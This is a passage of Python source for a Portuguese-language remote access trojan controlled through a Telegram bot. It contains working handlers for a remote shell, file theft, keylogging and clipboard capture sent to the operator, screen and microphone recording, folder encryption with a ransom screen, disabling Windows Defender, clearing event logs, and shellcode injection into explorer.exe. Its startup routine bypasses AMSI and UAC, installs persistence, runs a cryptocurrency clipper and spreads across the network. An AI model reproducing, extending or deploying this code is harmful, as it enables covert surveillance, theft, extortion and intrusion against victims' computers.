    def stop():
        if KeyloggerService._running:
            keyboard.unhook_all()
            KeyloggerService._running = False
            state.keylogger_active = False

    @staticmethod
    def get_and_clear() -> str:
        data = "\n".join(KeyloggerService._buffer)
        KeyloggerService._buffer.clear()
        return data

# ================= GERENCIAMENTO DE TÓPICOS (APRIMORADO) =================
class TopicManager:
    def __init__(self, mapping_file: Path):
        self._mapping_file = mapping_file
        self._cache: Dict[str, int] = {}
        self._lock = threading.Lock()
        self._load()

    def _load(self):
        if self._mapping_file.exists():
            try:
                self._cache = {k: int(v) for k, v in json.loads(self._mapping_file.read_text()).items()}
                logger.info("Mapeamento de tópicos carregado: %d entradas", len(self._cache))
            except Exception as e:
                logger.error("Erro ao carregar mapeamento de tópicos: %s", e)

    def _save(self):
        try:
            self._mapping_file.write_text(json.dumps(self._cache))
        except Exception as e:
            logger.error("Erro ao salvar mapeamento de tópicos: %s", e)

    def get(self, pc_name: str) -> Optional[int]:
        with self._lock:
            return self._cache.get(pc_name)

    def set(self, pc_name: str, topic_id: int):
        with self._lock:
            self._cache[pc_name] = topic_id
            self._save()
            logger.info("Tópico mapeado: %s → %d", pc_name, topic_id)

    async def create_topic(self, bot, pc_name: str, group_id: int) -> int:
        clean_name = pc_name[:128] or "PC_Desconhecido"
        try:
            chat = await bot.get_chat(group_id)
            if not chat.is_forum:
                raise RuntimeError(f"O grupo {group_id} não é um supergrupo com tópicos (fórum).")
            topic = await bot.create_forum_topic(
                chat_id=group_id,
                name=f"🖥️ {clean_name}",
                icon_color=0x6FB9F0,
                icon_custom_emoji_id=None
            )
            topic_id = topic.message_thread_id
            self.set(pc_name, topic_id)
            return topic_id
        except Exception as e:
            logger.error("Falha ao criar tópico para %s: %s", pc_name, e)
            try:
                topic = await bot.create_forum_topic(
                    chat_id=group_id,
                    name=f"PC_{uuid.uuid4().hex[:8]}",
                )
                topic_id = topic.message_thread_id
                self.set(pc_name, topic_id)
                return topic_id
            except Exception as e2:
                logger.error("Fallback de criação falhou: %s", e2)
                raise RuntimeError(f"Não foi possível criar tópico: {e} | {e2}")

    async def get_or_create(self, bot, pc_name: str, group_id: int) -> Optional[int]:
        existing = self.get(pc_name)
        if existing is not None:
            return existing
        try:
            return await self.create_topic(bot, pc_name, group_id)
        except Exception as e:
            logger.critical("Não foi possível obter/criar tópico para %s: %s", pc_name, e)
            return None

# ================= INSTÂNCIA DO GERENCIADOR DE TÓPICOS =================
topic_manager = TopicManager(TOPIC_MAP_FILE)

# ================= VERIFICAÇÃO DE TÓPICO (SEGURANÇA) =================
def is_target_pc(update: Update) -> bool:
    if update.effective_user.id != ADMIN_ID:
        return False
    msg = update.effective_message
    if not msg:
        return False
    if msg.chat.type == "private":
        return True
    if GROUP_ID and msg.chat_id == GROUP_ID:
        thread_id = msg.message_thread_id
        if not thread_id:
            return False
        mapping = topic_manager._cache
        for name, tid in mapping.items():
            if tid == thread_id and name == PC_NAME:
                return True
    return False

# ================= VARIÁVEIS GLOBAIS DE SERVIÇOS =================
black_screen_service: Optional[BlackScreenService] = None
wallpaper_service: Optional[WallpaperPersistenteService] = None
spam_mouse_service: Optional[SpamMouseService] = None
som_clique_service: Optional[SomCliqueService] = None
melt_screen_service: Optional[MeltScreenService] = None
matrix_service: Optional[MatrixScreenService] = None
glitch_service: Optional[GlitchScreenService] = None
ransom_service: Optional[RansomMessageService] = None
fake_update_service: Optional[FakeUpdateService] = None
realistic_bsod_service: Optional[RealisticBSODService] = None

# ================= HANDLERS DE COMANDOS (APENAS ADMIN E TÓPICO CORRETO) =================
async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != ADMIN_ID: return
    await update.message.reply_text("👁️ Olho de Deus online. Seu PC é o meu altar.")

async def cmd_comandos(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != ADMIN_ID: return
    texto = """<b>👁️ Me diga o que queres, filho meu:</b>

<b>Efeitos visuais:</b>
/mousebig – Cursor gigante
/spam_mouse – Mouse aleatório
/derreter – Tela derretendo
/matrix – Chuva Matrix
/glitch – Glitch visual
/rickroll – Rick Roll
/fake_update – Tela de atualização falsa
/bsod – Tela azul da morte (BSOD simulada)
/realbsod – Tela azul REALISTA (reinicia PC)

<b>Manipulação de entrada:</b>
/doido – Teclado doido
/doido_mouse – Inverter mouse
/bloquear_teclas – Bloquear teclas Win/Alt
/bloquear_mouse – Prender mouse
/teclado_troll – Digitar frases aleatórias
/clipboard_monitor – Monitorar área de transferência

<b>Sistema:</b>
/desativar_taskmgr – Bloquear Taskmgr
/reiniciar – Reiniciar PC
/desligar – Desligar PC
/desativar_defender – Desabilita Windows Defender
/limpar_logs – Apaga logs do sistema

<b>Espionagem:</b>
/print – Screenshot
/gravar – Gravar tela 3 min
/capturar – Coletar dados sensíveis + carteiras + senhas + Wi‑Fi + Discord
/gravar_microfone – Gravar microfone
/localizacao_exata – GeoIP
/listar_processos – Listar processos

<b>Controle remoto (RAT):</b>
/cmd &lt;comando&gt; – Executar comando shell
/listdir &lt;caminho&gt; – Listar diretório
/download &lt;caminho&gt; – Baixar arquivo do PC
/upload &lt;caminho_destino&gt; – Enviar arquivo para o PC
/backdoor_reverso – Shell reverso (Netcat)

<b>Criptografia:</b>
/criptografar &lt;pasta&gt; – Criptografar pasta
/descriptografar – Reverter criptografia

<b>Gestão do bot:</b>
/funcoes_ativadas – Lista funções ativas
/desligar_funcao – Desativar função específica
/loop – Ativar persistência pós‑reboot
/restaurar – Restaurar tudo
/sair – GRAND FINALE: limpeza profunda e reboot
"""
    await update.message.reply_text(texto, parse_mode="HTML")

# ------------------ EFEITOS ------------------
async def cmd_mousebig(update, context):
    if not is_target_pc(update): return
    try:
        ctypes.windll.user32.SystemParametersInfoW(0x2025, 0, 255, 0)
        state.mouse_gigante = True
        await update.message.reply_text("🐘 Mouse GIGANTE!")
    except Exception as e: await update.message.reply_text(f"❌ Erro: {e}")

async def cmd_doido(update, context):
    if not is_target_pc(update): return
    state.teclado_doido = True
    await update.message.reply_text("🤪 Teclado DOIDO! 'A' vira 'Q'... (simulação)")

async def cmd_doido_mouse(update, context):
    if not is_target_pc(update): return
    try:
        ctypes.windll.user32.SwapMouseButton(1)
        state.mouse_invertido = True
        await update.message.reply_text("🖱️ Mouse INVERTIDO!")
    except: pass

async def cmd_rickroll(update, context):
    if not is_target_pc(update): return
    webbrowser.open("https://www.youtube.com/watch?v=dQw4w9WgXcQ")
    await update.message.reply_text("🎵 Never gonna give you up!")

async def cmd_spam_mouse(update, context):
    global spam_mouse_service
    if not is_target_pc(update): return
    if spam_mouse_service and spam_mouse_service._running:
        await update.message.reply_text("⚠️ Já ativo."); return
    spam_mouse_service = SpamMouseService()
    spam_mouse_service.start()
    await update.message.reply_text("🐭 SPAM de mouse ativado!")

async def cmd_status_zueira(update, context):
    if not is_target_pc(update): return
    await update.message.reply_text(f"👁️ O computador **{PC_NAME}** está sob vigilância do Olho de Deus.", parse_mode="Markdown")

async def cmd_localizacao_exata(update, context):
    if not is_target_pc(update): return
    try:
        ip = urllib.request.urlopen("https://api.ipify.org").read().decode()
        info = urllib.request.urlopen(f"https://ipapi.co/{ip}/json/").read().decode()
        await update.message.reply_text(f"📍 Localização:\n`{info}`", parse_mode="Markdown")
    except Exception as e: await update.message.reply_text(f"❌ Erro: {e}")

async def cmd_desativar_taskmgr(update, context):
    if not is_target_pc(update): return
    try:
        key = winreg.CreateKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Policies\System")
        winreg.SetValueEx(key, "DisableTaskMgr", 0, winreg.REG_DWORD, 1)
        winreg.CloseKey(key)
        await update.message.reply_text("🚫 Task Manager desativado!")
    except: pass

async def cmd_reiniciar(update, context):
    if not is_target_pc(update): return
    await update.message.reply_text("🔄 Reiniciando...")
    os.system("shutdown /r /t 0")

async def cmd_desligar(update, context):
    if not is_target_pc(update): return
    await update.message.reply_text("⏹️ Desligando...")
    os.system("shutdown /s /t 0")

# ------------------ NOVOS COMANDOS DE SISTEMA ------------------
async def cmd_desativar_defender(update, context):
    if not is_target_pc(update): return
    disable_defender()
    state.defender_disabled = True
    await update.message.reply_text("🛡️ Windows Defender desativado (via registro + PowerShell).")

async def cmd_limpar_logs(update, context):
    if not is_target_pc(update): return
    clear_event_logs()
    state.logs_cleared = True
    await update.message.reply_text("🧹 Logs do sistema (Security, System, Application) foram apagados.")

# ------------------ ESPIONAGEM ------------------
async def cmd_print(update, context):
    if not is_target_pc(update): return
    img = await asyncio.to_thread(ScreenshotService.capture)
    await update.message.reply_photo(img, caption=f"📸 {datetime.now().strftime('%H:%M:%S')}")

async def cmd_gravar(update, context):
    if not is_target_pc(update): return
    if not CV2_AVAILABLE:
        await update.message.reply_text("❌ OpenCV não instalado."); return
    await update.message.reply_text("📹 Gravando 3 minutos...")
    output_file = await asyncio.to_thread(ScreenRecorderService.record, 180)
    if output_file and output_file.exists():
        with open(output_file, "rb") as f:
            await update.message.reply_document(f, filename=output_file.name, caption="📹 Gravação!")
    else: await update.message.reply_text("❌ Falha.")

async def cmd_capturar(update, context):
    if not is_target_pc(update): return
    await CaptureService.full_capture(context, update)

async def cmd_gravar_microfone(update, context):
    if not is_target_pc(update): return
    if not AUDIO_AVAILABLE: await update.message.reply_text("❌ PyAudio não instalado."); return
    await update.message.reply_text("🎙️ Gravando microfone por 30 segundos...")
    out = await asyncio.to_thread(MicrophoneRecorder.record, 30, None)
    if out and out.exists():
        with open(out, "rb") as f: await update.message.reply_audio(f, filename=out.name, caption="🎧 Áudio capturado")
        out.unlink()
    else: await update.message.reply_text("❌ Falha na gravação.")

# ------------------ NOVOS COMANDOS DE PERTURBAÇÃO ------------------
async def cmd_fake_update(update, context):
    global fake_update_service
    if not is_target_pc(update): return
    if fake_update_service and fake_update_service._running:
        await update.message.reply_text("⚠️ Atualização falsa já em andamento."); return
    fake_update_service = FakeUpdateService()
    fake_update_service.start()
    state.fake_update_active = True
    await update.message.reply_text("🔄 Tela de atualização falsa iniciada!")

async def cmd_bsod(update, context):
    if not is_target_pc(update): return
    await update.message.reply_text("💀 Acionando BSOD simulada... O sistema será reiniciado.")
    BSODService.trigger()
    state.bsod_active = True

async def cmd_realbsod(update, context):
    global realistic_bsod_service
    if not is_target_pc(update): return
    if realistic_bsod_service and realistic_bsod_service._running:
        await update.message.reply_text("⚠️ BSOD realista já em andamento."); return
    realistic_bsod_service = RealisticBSODService()
    realistic_bsod_service.start()
    state.bsod_active = True
    await update.message.reply_text("🟦 Tela azul realista ativada! O PC reiniciará automaticamente.")

async def cmd_clipboard_monitor(update, context):
    if not is_target_pc(update): return
    if state.clipboard_monitor_active:
        await update.message.reply_text("⚠️ Monitor de clipboard já ativo."); return
    ClipboardMonitorService.start()
    context.job_queue.run_repeating(envia_clipboard_log, interval=30, first=10, chat_id=update.effective_chat.id)
    await update.message.reply_text("📋 Monitor de área de transferência ativado. Enviando logs a cada 30s.")

# ------------------ CONTROLE REMOTO (RAT) ------------------
async def cmd_shell(update, context):
    if not is_target_pc(update): return
    if not context.args:
        await update.message.reply_text("❌ Uso: /cmd <comando>")
        return
    command = " ".join(context.args)
    try:
        proc = await asyncio.to_thread(subprocess.run, command, shell=True, capture_output=True, text=True, timeout=30)
        output = proc.stdout + proc.stderr
        if not output.strip(): output = "(sem saída)"
        await update.message.reply_text(f"💻 **Resultado:**\n<pre>{output[:4000]}</pre>", parse_mode="HTML")
    except subprocess.TimeoutExpired:
        await update.message.reply_text("⏳ Comando excedeu o tempo limite (30s).")
    except Exception as e:
        await update.message.reply_text(f"❌ Erro: {e}")

async def cmd_listdir(update, context):
    if not is_target_pc(update): return
    caminho = " ".join(context.args) if context.args else "."
    try:
        p = Path(caminho).expanduser().resolve()
        if not p.exists():
            await update.message.reply_text("❌ Caminho não existe.")
            return
        if p.is_file():
            info = f"Arquivo: {p.name} ({p.stat().st_size} bytes)"
            await update.message.reply_text(info)
            return
        items = list(p.iterdir())
        lines = []
        for item in sorted(items, key=lambda x: (not x.is_dir(), x.name.lower()))[:200]:
            tipo = "📁" if item.is_dir() else "📄"
            try:
                size = item.stat().st_size
            except:
                size = 0
            lines.append(f"{tipo} {item.name} ({size} bytes)")
        text = f"**{p}**\n" + "\n".join(lines)
        await update.message.reply_text(text[:4000], parse_mode="Markdown")
    except Exception as e:
        await update.message.reply_text(f"❌ Erro: {e}")

async def cmd_download(update, context):
    if not is_target_pc(update): return
    if not context.args:
        await update.message.reply_text("❌ Uso: /download <caminho>")
        return
    caminho = Path(" ".join(context.args)).expanduser().resolve()
    if not caminho.exists():
        await update.message.reply_text("❌ Arquivo não encontrado.")
        return
    if caminho.is_dir():
        await update.message.reply_text("❌ É um diretório. Use /download para arquivos individuais.")
        return
    try:
        if caminho.stat().st_size > 50 * 1024 * 1024:
            await update.message.reply_text("⚠️ Arquivo maior que 50 MB. Envio pode falhar.")
        with open(caminho, "rb") as f:
            await update.message.reply_document(f, filename=caminho.name)
    except Exception as e:
        await update.message.reply_text(f"❌ Erro ao baixar: {e}")

async def cmd_upload(update, context):
    if not is_target_pc(update): return
    if not context.args:
        await update.message.reply_text("❌ Uso: /upload <caminho_destino>")
        return
    destino = Path(" ".join(context.args)).expanduser().resolve()
    context.user_data["upload_dest"] = destino
    await update.message.reply_text(f"📤 Envie o arquivo agora. Destino: `{destino}`", parse_mode="Markdown")

async def handle_upload(update, context):
    if not is_target_pc(update): return
    destino = context.user_data.get("upload_dest")
    if not destino:
        await update.message.reply_text("❌ Nenhum destino configurado. Use /upload primeiro.")
        return
    doc = update.message.document
    if not doc:
        await update.message.reply_text("❌ Envie um documento.")
        return
    try:
        file = await context.bot.get_file(doc.file_id)
        os.makedirs(destino.parent, exist_ok=True)
        await file.download_to_drive(str(destino))
        await update.message.reply_text(f"✅ Arquivo salvo em `{destino}`", parse_mode="Markdown")
    except Exception as e:
        await update.message.reply_text(f"❌ Erro ao salvar: {e}")
    finally:
        context.user_data.pop("upload_dest", None)

async def cmd_backdoor_reverso(update, context):
    if not is_target_pc(update): return
    args = context.args
    host = args[0] if len(args) > 0 else "127.0.0.1"
    port = int(args[1]) if len(args) > 1 else 4444
    ReverseShell.start(host, port)
    await update.message.reply_text(f"🔌 Backdoor reverso {host}:{port}")

async def cmd_teclado_troll(update, context):
    if not is_target_pc(update): return
    if not KEYBOARD_AVAILABLE: await update.message.reply_text("❌ Biblioteca 'keyboard' não disponível."); return
    if state.teclado_troll_active: await update.message.reply_text("⚠️ Teclado troll já ativo."); return
    TecladoTrollService.start()
    await update.message.reply_text("⌨️ Modo troll ativado!")

async def cmd_desabilitar_usb(update, context):
    if not is_target_pc(update): return
    if state.usb_disabled: await update.message.reply_text("⚠️ USB já desabilitadas."); return
    USBService.disable()
    await update.message.reply_text("🔌 Portas USB desabilitadas!")

async def cmd_criptografar(update, context):
    if not is_target_pc(update): return
    args = context.args
    if not args:
        await update.message.reply_text("❌ Use: /criptografar <caminho>"); return
    caminho = Path(" ".join(args))
    if not caminho.exists() or not caminho.is_dir():
        await update.message.reply_text("❌ Diretório inválido."); return
    crypto = CryptoService(CRYPTO_PASSWORD)
    if not crypto.is_safe_path(caminho):
        await update.message.reply_text("⚠️ Diretório protegido."); return
    await update.message.reply_text(f"🔒 Criptografando {caminho}...")
    try:
        count = await asyncio.to_thread(crypto.encrypt_dir, caminho, CRYPTO_LOG)
        await update.message.reply_text(f"✅ {count} arquivos criptografados!")
    except Exception as e: await update.message.reply_text(f"❌ Erro: {e}")

async def cmd_descriptografar(update, context):
    if not is_target_pc(update): return
    if not CRYPTO_LOG.exists():
        await update.message.reply_text("❌ Nenhum log de criptografia."); return
    await update.message.reply_text("🔓 Descriptografando...")
    crypto = CryptoService(CRYPTO_PASSWORD)
    try:
        count = await asyncio.to_thread(crypto.decrypt_all, CRYPTO_LOG)
        await update.message.reply_text(f"✅ {count} arquivos descriptografados!")
    except Exception as e: await update.message.reply_text(f"❌ Erro: {e}")

async def cmd_derreter(update, context):
    global melt_screen_service
    if not is_target_pc(update): return
    if not CV2_AVAILABLE: await update.message.reply_text("❌ OpenCV necessário."); return
    if melt_screen_service and melt_screen_service._running:
        await update.message.reply_text("⚠️ Derreter já ativo."); return
    melt_screen_service = MeltScreenService()
    melt_screen_service.start()
    state.derreter_active = True
    await update.message.reply_text("🌀 Tela derretendo!")

async def cmd_matrix(update, context):
    global matrix_service
    if not is_target_pc(update): return
    if matrix_service and matrix_service._running:
        await update.message.reply_text("⚠️ Matrix já ativa."); return
    matrix_service = MatrixScreenService()
    matrix_service.start()
    state.matrix_active = True
    await update.message.reply_text("🟢 Modo Matrix ativado!")

async def cmd_glitch(update, context):
    global glitch_service
    if not is_target_pc(update): return
    if not CV2_AVAILABLE: await update.message.reply_text("❌ OpenCV necessário."); return
    if glitch_service and glitch_service._running:
        await update.message.reply_text("⚠️ Glitch já ativo."); return
    glitch_service = GlitchScreenService()
    glitch_service.start()
    state.glitch_active = True
    await update.message.reply_text("🌀 Tela com glitch ativada!")

async def cmd_keylogger(update, context):
    if not is_target_pc(update): return
    if not KEYBOARD_AVAILABLE: await update.message.reply_text("❌ Biblioteca keyboard não instalada."); return
    if state.keylogger_active: await update.message.reply_text("⚠️ Keylogger já ativo."); return
    KeyloggerService.start()
    context.job_queue.run_repeating(envia_log, interval=30, first=10, chat_id=update.effective_chat.id)
    await update.message.reply_text("⌨️ Keylogger ativado. Enviando logs a cada 30s.")

async def cmd_bloquear_mouse(update, context):
    if not is_target_pc(update): return
    if state.mouse_blocked: await update.message.reply_text("⚠️ Mouse já bloqueado."); return
    MouseBlockerService.start()
    await update.message.reply_text("🖱️ Mouse bloqueado no centro!")

async def cmd_msg_resgate(update, context):
    global ransom_service
    if not is_target_pc(update): return
    if ransom_service and ransom_service._running:
        await update.message.reply_text("⚠️ Mensagem de resgate já ativa."); return
    texto = " ".join(context.args) if context.args else None
    ransom_service = RansomMessageService(texto)
    ransom_service.start()
    await update.message.reply_text("💰 Tela de resgate exibida!")

# ------------------ SISTEMA ------------------
async def cmd_funcoes_ativadas(update, context):
    if not is_target_pc(update): return
    active = state.get_active_list()
    if not active:
        await update.message.reply_text("📊 Nenhuma função ativa."); return
    await update.message.reply_text(f"📊 **Funções ativas:**\n" + "\n".join([f"• {f}" for f in active]), parse_mode="Markdown")

async def cmd_desligar_funcao(update, context):
    if not is_target_pc(update): return
    active = state.get_active_list()
    if not active:
        await update.message.reply_text("📊 Nenhuma função ativa."); return
    buttons = [[InlineKeyboardButton(f"❌ {func_name}", callback_data=f"disable_{func_name}")] for func_name in active]
    await update.message.reply_text("🗑️ Selecione a função para DESATIVAR:", reply_markup=InlineKeyboardMarkup(buttons))

async def callback_desligar_funcao(update, context):
    if not is_target_pc(update): return
    global black_screen_service, wallpaper_service, spam_mouse_service, som_clique_service, melt_screen_service, matrix_service, glitch_service, ransom_service, fake_update_service, realistic_bsod_service
    q = update.callback_query
    await q.answer()
    func_name = q.data.replace("disable_", "")
    # Lógica para desativar a função correspondente (idêntica à versão anterior, mas expandida)
    if func_name == "telapreta" and black_screen_service:
        black_screen_service.stop(); black_screen_service = None; state.telapreta_active = False
    elif func_name == "doido_mouse":
        try: ctypes.windll.user32.SwapMouseButton(0)
        except: pass
        state.mouse_invertido = False
    elif func_name == "mousebig":
        try: ctypes.windll.user32.SystemParametersInfoW(0x2025, 0, 0, 0)
        except: pass
        state.mouse_gigante = False
    elif func_name == "doido": state.teclado_doido = False
    elif func_name == "wallpaper_persistente" and wallpaper_service:
        wallpaper_service.stop(); wallpaper_service = None; state.wallpaper_persistente = False
    elif func_name == "rotate":
        try: os.system("display64.exe /rotate:0")
        except: pass
        state.tela_girada = False
    elif func_name == "spam_mouse" and spam_mouse_service:
        spam_mouse_service.stop(); spam_mouse_service = None
    elif func_name == "som_clique" and som_clique_service:
        som_clique_service.stop(); som_clique_service = None
    elif func_name == "bloquear_teclas": KeyBlocker.stop()
    elif func_name == "teclado_troll": TecladoTrollService.stop()
    elif func_name == "desabilitar_usb": USBService.enable()
    elif func_name == "monitor_off": MonitorService.ligar()
    elif func_name == "derreter" and melt_screen_service:
        melt_screen_service.stop(); melt_screen_service = None; state.derreter_active = False
    elif func_name == "matrix" and matrix_service:
        matrix_service.stop(); matrix_service = None; state.matrix_active = False
    elif func_name == "glitch" and glitch_service:
        glitch_service.stop(); glitch_service = None; state.glitch_active = False
    elif func_name == "keylogger": KeyloggerService.stop()
    elif func_name == "bloquear_mouse": MouseBlockerService.stop()
    elif func_name == "msg_resgate" and ransom_service:
        ransom_service.stop(); ransom_service = None
    elif func_name == "clipboard_monitor": ClipboardMonitorService.stop()
    elif func_name == "fake_update" and fake_update_service:
        fake_update_service.stop(); fake_update_service = None; state.fake_update_active = False
    elif func_name == "bsod":
        if realistic_bsod_service:
            realistic_bsod_service.stop(); realistic_bsod_service = None
        state.bsod_active = False
    elif func_name == "defender_disabled": pass  # não pode ser desfeito facilmente, mas o estado é limpo
    elif func_name == "logs_cleared": pass
    state.save_state()
    await q.edit_message_text(f"✅ Função '{func_name}' DESATIVADA!")

async def cmd_loop(update, context):
    if not is_target_pc(update): return
    LoopManager.set_active(True)
    await update.message.reply_text("🔄 **LOOP ATIVADO!** Após reinicialização, as funções ativas serão reativadas automaticamente.", parse_mode="Markdown")

async def cmd_restaurar(update, context):
    if not is_target_pc(update): return
    global black_screen_service, wallpaper_service, spam_mouse_service, som_clique_service, melt_screen_service, matrix_service, glitch_service, ransom_service, fake_update_service, realistic_bsod_service
    await update.message.reply_text("🛡️ **RESTAURANDO SISTEMA...**")
    restored = []
    # (lista completa de restaurações, igual ao original)
    if black_screen_service:
        black_screen_service.stop(); black_screen_service = None; restored.append("🖥️ Tela preta")
    if wallpaper_service:
        wallpaper_service.stop(); wallpaper_service = None; restored.append("🖼️ Wallpaper")
    if spam_mouse_service:
        spam_mouse_service.stop(); spam_mouse_service = None; restored.append("🐭 Spam mouse")
    if som_clique_service:
        som_clique_service.stop(); som_clique_service = None; restored.append("🔊 Som clique")
    if melt_screen_service:
        melt_screen_service.stop(); melt_screen_service = None; restored.append("🌀 Tela derretendo")
    if matrix_service:
        matrix_service.stop(); matrix_service = None; restored.append("🟢 Matrix")
    if glitch_service:
        glitch_service.stop(); glitch_service = None; restored.append("🌀 Glitch")
    if ransom_service:
        ransom_service.stop(); ransom_service = None; restored.append("💰 Msg resgate")
    if fake_update_service:
        fake_update_service.stop(); fake_update_service = None; restored.append("🔄 Fake update")
    if realistic_bsod_service:
        realistic_bsod_service.stop(); realistic_bsod_service = None; restored.append("🟦 BSOD realista")
    try: ctypes.windll.user32.SwapMouseButton(0); restored.append("🖱️ Mouse normal")
    except: pass
    try: ctypes.windll.user32.SystemParametersInfoW(0x2025, 0, 0, 0); restored.append("🐭 Cursor normal")
    except: pass
    try: os.system("display64.exe /rotate:0"); restored.append("📐 Tela normal")
    except: pass
    try:
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Policies\System", 0, winreg.KEY_SET_VALUE)
        winreg.DeleteValue(key, "DisableTaskMgr"); winreg.CloseKey(key)
        restored.append("✅ Task Manager")
    except: pass
    if CRYPTO_LOG.exists():
        try:
            crypto = CryptoService(CRYPTO_PASSWORD)
            count = await asyncio.to_thread(crypto.decrypt_all, CRYPTO_LOG)
            restored.append(f"🔐 {count} arquivos descriptografados")
        except Exception as e: logger.error(f"Erro descriptografando: {e}")
    if state.teclas_bloqueadas: KeyBlocker.stop(); restored.append("🔓 Teclas desbloqueadas")
    if state.teclado_troll_active: TecladoTrollService.stop(); restored.append("⌨️ Teclado troll desativado")
    if state.usb_disabled: USBService.enable(); restored.append("🔌 USB reativadas")
    if state.monitor_off: MonitorService.ligar(); restored.append("🖥️ Monitor ligado")
    if ReverseShell._running: ReverseShell.stop(); restored.append("🔌 Backdoor fechado")
    if state.clipboard_monitor_active: ClipboardMonitorService.stop(); restored.append("📋 Clipboard monitor")
    state.deactivate_all()
    if STATE_FILE.exists(): STATE_FILE.unlink()
    if WALLPAPER_FILE.exists(): WALLPAPER_FILE.unlink()
    LoopManager.clear()
    restored.append("🔄 Loop desativado")
    await update.message.reply_text(f"🏆 **RESTAURAÇÃO CONCLUÍDA!**\n\n" + "\n".join(restored))

async def cmd_sair(update, context):
    if not is_target_pc(update): return
    await cmd_restaurar(update, context)
    AutoPersistence.uninstall()
    DeepCleaner.wipe_traces()
    DeepCleaner.delete_self_on_reboot()
    await update.message.reply_text("💀 **GRAND FINALE**\nTodas as evidências foram removidas.\nReiniciando o sistema...", parse_mode="Markdown")
    await asyncio.sleep(2)
    os.system("shutdown /r /t 0")
    sys.exit(0)

async def cmd_desligar_monitor(update, context):
    if not is_target_pc(update): return
    MonitorService.desligar()
    await update.message.reply_text("🖥️ Monitor desligado! Mova o mouse para ligar novamente.")

async def cmd_listar_processos(update, context):
    if not is_target_pc(update): return
    lista = ProcessService.listar()
    if lista: await update.message.reply_text(f"📋 **Processos:**\n<code>{lista}</code>", parse_mode="HTML")
    else: await update.message.reply_text("❌ Não foi possível listar.")

async def cmd_bloquear_teclas(update, context):
    if not is_target_pc(update): return
    if state.teclas_bloqueadas: await update.message.reply_text("⚠️ Teclas já bloqueadas."); return
    KeyBlocker.start()
    await update.message.reply_text("🔒 Teclas Windows e Ctrl+Alt+Del bloqueadas!")

async def handle_wallpaper_image(update, context):
    if not is_target_pc(update): return
    photo = update.message.photo[-1]
    file = await context.bot.get_file(photo.file_id)
    await file.download_to_drive(WALLPAPER_FILE)
    global wallpaper_service
    if wallpaper_service and wallpaper_service._running:
        wallpaper_service.stop()
    wallpaper_service = WallpaperPersistenteService(str(WALLPAPER_FILE))
    wallpaper_service.start()
    state.wallpaper_persistente = True
    await update.message.reply_text("🖼️ Wallpaper do Olho de Deus definido e exibido em tela cheia!")

# ================= ENVIO DE LOGS (KEYLOGGER E CLIPBOARD) =================
async def envia_log(context: ContextTypes.DEFAULT_TYPE):
    data = KeyloggerService.get_and_clear()
    if data:
        await context.bot.send_message(chat_id=context.job.chat_id, text=f"📋 Keylog:\n<code>{data[:3000]}</code>", parse_mode="HTML")

async def envia_clipboard_log(context: ContextTypes.DEFAULT_TYPE):
    data = ClipboardMonitorService.get_and_clear()
    if data:
        await context.bot.send_message(chat_id=context.job.chat_id, text=f"📋 Clipboard:\n<code>{data[:3000]}</code>", parse_mode="HTML")

# ================= INJEÇÃO EM EXPLORER.EXE =================
async def cmd_inject(update, context):
    if not is_target_pc(update): return
    shellcode = (
        b"\x31\xd2\x52\x68\x6f\x6f\x6f\x21\x68\x48\x65\x6c\x6c"
        b"\x89\xe0\x52\x50\x52\x51\x52\xff\x15\x00\x00\x00\x00\xc3"
    )
    pid = next((p.pid for p in psutil.process_iter() if p.name().lower() == "explorer.exe"), None)
    if not pid:
        await update.message.reply_text("explorer.exe não encontrado.")
        return
    PROCESS_ALL_ACCESS = 0x1F0FFF
    k32 = ctypes.windll.kernel32
    h_process = k32.OpenProcess(PROCESS_ALL_ACCESS, False, pid)
    if not h_process:
        await update.message.reply_text("Falha ao abrir processo.")
        return
    addr = k32.VirtualAllocEx(h_process, 0, len(shellcode), 0x1000, 0x40)
    if not addr:
        await update.message.reply_text("Falha ao alocar memória.")
        return
    written = ctypes.c_size_t(0)
    k32.WriteProcessMemory(h_process, addr, shellcode, len(shellcode), ctypes.byref(written))
    k32.CreateRemoteThread(h_process, None, 0, addr, 0, 0, 0)
    await update.message.reply_text("✅ Shellcode injetado no explorer.exe!")

# ================= FUNÇÃO PARA ENVIAR RELATÓRIO INICIAL =================
async def send_startup_info(app: Application):
    try:
        report = SystemInfo.get_full_report()
        if GROUP_ID:
            topic_id = await topic_manager.get_or_create(app.bot, PC_NAME, GROUP_ID)
            if topic_id is not None:
                await app.bot.send_message(
                    chat_id=GROUP_ID,
                    message_thread_id=topic_id,
                    text=report,
                    parse_mode="Markdown"
                )
                logger.info("Relatório inicial enviado ao tópico %d.", topic_id)
            else:
                await app.bot.send_message(
                    chat_id=ADMIN_ID,
                    text=f"⚠️ Não foi possível criar tópico para `{PC_NAME}`.\n\n{report}",
                    parse_mode="Markdown"
                )
        else:
            await app.bot.send_message(chat_id=ADMIN_ID, text=report, parse_mode="Markdown")
    except Exception as e:
        logger.error("Erro em send_startup_info: %s", e)

# ================= MAIN =================
async def main():
    bypass_amsi()
    unhook_ntdll()
    uac_bypass_fodhelper()  # tenta bypass UAC se não admin

    AutoPersistence.install()
    logger.info("Persistência instalada.")

    # Desabilita Defender silenciosamente
    threading.Thread(target=disable_defender, daemon=True).start()

    # Inicia o clipper de criptomoeda
    CryptoAddressSwapper.start_monitor()

    # Propagação discreta em rede
    threading.Thread(target=NetworkPropagation.spread, daemon=True).start()

    app = Application.builder().token(TOKEN).build()
    admin_filter = filters.User(user_id=ADMIN_ID)

    handlers = {
        "start": cmd_start,
        "comandos": cmd_comandos,
        "mousebig": cmd_mousebig,
        "doido": cmd_doido,
        "doido_mouse": cmd_doido_mouse,
        "rickroll": cmd_rickroll,
        "spam_mouse": cmd_spam_mouse,
        "status_zueira": cmd_status_zueira,
        "localizacao_exata": cmd_localizacao_exata,
        "desativar_taskmgr": cmd_desativar_taskmgr,
        "reiniciar": cmd_reiniciar,
        "desligar": cmd_desligar,
        "print": cmd_print,
        "gravar": cmd_gravar,
        "capturar": cmd_capturar,
        "funcoes_ativadas": cmd_funcoes_ativadas,
        "desligar_funcao": cmd_desligar_funcao,
        "loop": cmd_loop,
        "restaurar": cmd_restaurar,
        "sair": cmd_sair,
        "desligar_monitor": cmd_desligar_monitor,
        "listar_processos": cmd_listar_processos,
        "bloquear_teclas": cmd_bloquear_teclas,
